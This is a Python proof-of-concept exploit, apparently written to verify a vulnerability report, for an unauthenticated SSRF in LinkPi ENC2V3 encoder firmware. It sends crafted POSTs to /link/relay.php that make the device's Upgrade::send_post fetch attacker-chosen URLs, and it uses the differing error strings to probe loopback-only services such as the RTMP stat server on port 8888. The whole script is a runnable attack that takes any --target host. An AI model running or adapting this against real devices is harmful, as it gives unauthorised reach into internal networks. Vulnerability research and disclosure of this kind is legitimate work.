#!/usr/bin/env python3
"""VULN-relay-upgrade-ssrf - LinkPi ENC2V3 20260930 unauthenticated SSRF
through /link/relay.php -> Link\\Ctx\\Upgrade::send_post.

Chain (all through the nginx front-end on port 80, no authentication):

  1. POST /link/relay.php  {"url":"Upgrade/send_post","data":"http://<url>"}
       relay.php is the unauthenticated dispatcher of CVE-2026-155911:
       url "Upgrade/send_post" -> new Link\\Ctx\\Upgrade -> invokeArgs($obj,
       [$param['data']]) -> send_post($url)   (second arg $data defaults to
       null, so the helper performs a plain GET with file_get_contents()).

  2. /link/webflex/link/ctx/upgrade.php (send_post, ~line 64-91):

         $json = file_get_contents($url, false, $context);   // GET
         ...
         $retVal = json_decode($json, JSON_UNESCAPED_UNICODE);
         return $this->handleRet($retVal["data"], 'success', ...);

     A 200 response whose body is JSON with a "data" member is reflected
     verbatim back in the relay response.  A 200 response that is *not*
     JSON gives the msg "返回格式异常" (data "500"); a closed port gives
     "请求异常" (data null); a 404 gives "函数未找到".

  3. Proof of the server-side fetch: the container-only probe listener
     (setup: busybox httpd bound to 127.0.0.1:18080, CGI `probe` echoes
     its QUERY_STRING as {"data":"probe:<qs>"}).  It is not published by
     docker (only 80/tcp is), so an untrusted client cannot reach it
     directly; only the php-fpm process can.  The relay response comes
     back with "probe:n=<REPRO_NONCE>&k=<hex>" in "data" -> SSRF.

  4. Internal-only reach: 127.0.0.1:8888 is the vendor nginx RTMP stat
     server (nginx.conf server block, loopback only, socket never
     published).  Through the same send_post it answers 200 XML, which
     send_post reports as "返回格式异常" - distinguishable from the
     closed-port control ("请求异常").

Setup (outside the PoC, documented in the report): docker exec starts
the one-shot busybox httpd CGI probe listener on 127.0.0.1:18080 inside
the container.  Nothing in the image is modified.

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
    and is also embedded in the SSRF target URL (so it is in the pcap body).
"""
import argparse
import json
import os
import secrets
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def relay(base, url, data):
    payload = json.dumps({"url": url, "data": data})
    return http_request(base + "/link/relay.php", method="POST",
                        headers={"Content-Type": "application/json"},
                        data=payload.encode("utf-8"))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    token = secrets.token_hex(4)
    n = nonce()
    marker = "probe:n=%s&k=%s" % (n, token)
    ssrf_url = "http://127.0.0.1:18080/cgi-bin/probe?n=%s&k=%s" % (n, token)
    closed_url = "http://127.0.0.1:1/x"
    rtmp_url = "http://127.0.0.1:8888/stat"

    checks = Checks()
    evidence_parts = []

    # 1. control: UI is session gated
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # 2. control: probe listener is loopback-only; untrusted client cannot reach it
    st, _, _ = http_request("http://%s:18080/cgi-bin/probe?direct=1" % host, timeout=3)
    checks.add("control: direct GET to the loopback-only probe listener (host:18080) from the untrusted client fails",
               st == 0, "HTTP %s" % st)

    # 3. control: send_post to a closed loopback port -> 请求异常 (data null)
    st, _, body = relay(base, "Upgrade/send_post", closed_url)
    checks.add("control: relay Upgrade/send_post to closed loopback port 127.0.0.1:1 -> error 请求异常 (no service)",
               st == 200 and '"error"' in body and "请求异常" in body,
               "HTTP %s body[:120]=%r" % (st, body[:120].replace("\n", " ")))

    # 4. trigger: unauth relay -> Upgrade::send_post fetches the loopback-only probe listener
    st, _, body = relay(base, "Upgrade/send_post", ssrf_url)
    ok = st == 200 and "success" in body and marker in body
    checks.add("trigger: POST /link/relay.php Upgrade/send_post url=127.0.0.1:18080 -> response data echoes %r"
               % marker[:60], ok, "HTTP %s body[:200]=%r" % (st, body[:200].replace("\n", " ")))
    if ok:
        evidence_parts.append("send_post GET %s -> echoed %r" % (ssrf_url[:60], marker))

    # 5. verify: internal-only vendor nginx RTMP stat on 127.0.0.1:8888 (not published)
    #    answers 200 XML -> send_post reports 返回格式异常; closed port gave 请求异常.
    st, _, body = relay(base, "Upgrade/send_post", rtmp_url)
    checks.add("verify: SSRF reached loopback-only vendor nginx RTMP stat 127.0.0.1:8888/stat (200 XML -> 返回格式异常)",
               st == 200 and '"error"' in body and "返回格式异常" in body,
               "HTTP %s body[:120]=%r" % (st, body[:120].replace("\n", " ")))
    if st == 200 and "返回格式异常" in body:
        evidence_parts.append("loopback-only 127.0.0.1:8888/stat reached (200 XML -> 返回格式异常)")

    # 6. control: web tier unaffected
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php after trigger -> still 302 (web tier unaffected)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # let dumpcap flush the last exchange to disk before repro-verify stops/archives it
    time.sleep(1.0)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "unauthenticated SSRF via Upgrade::send_post")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
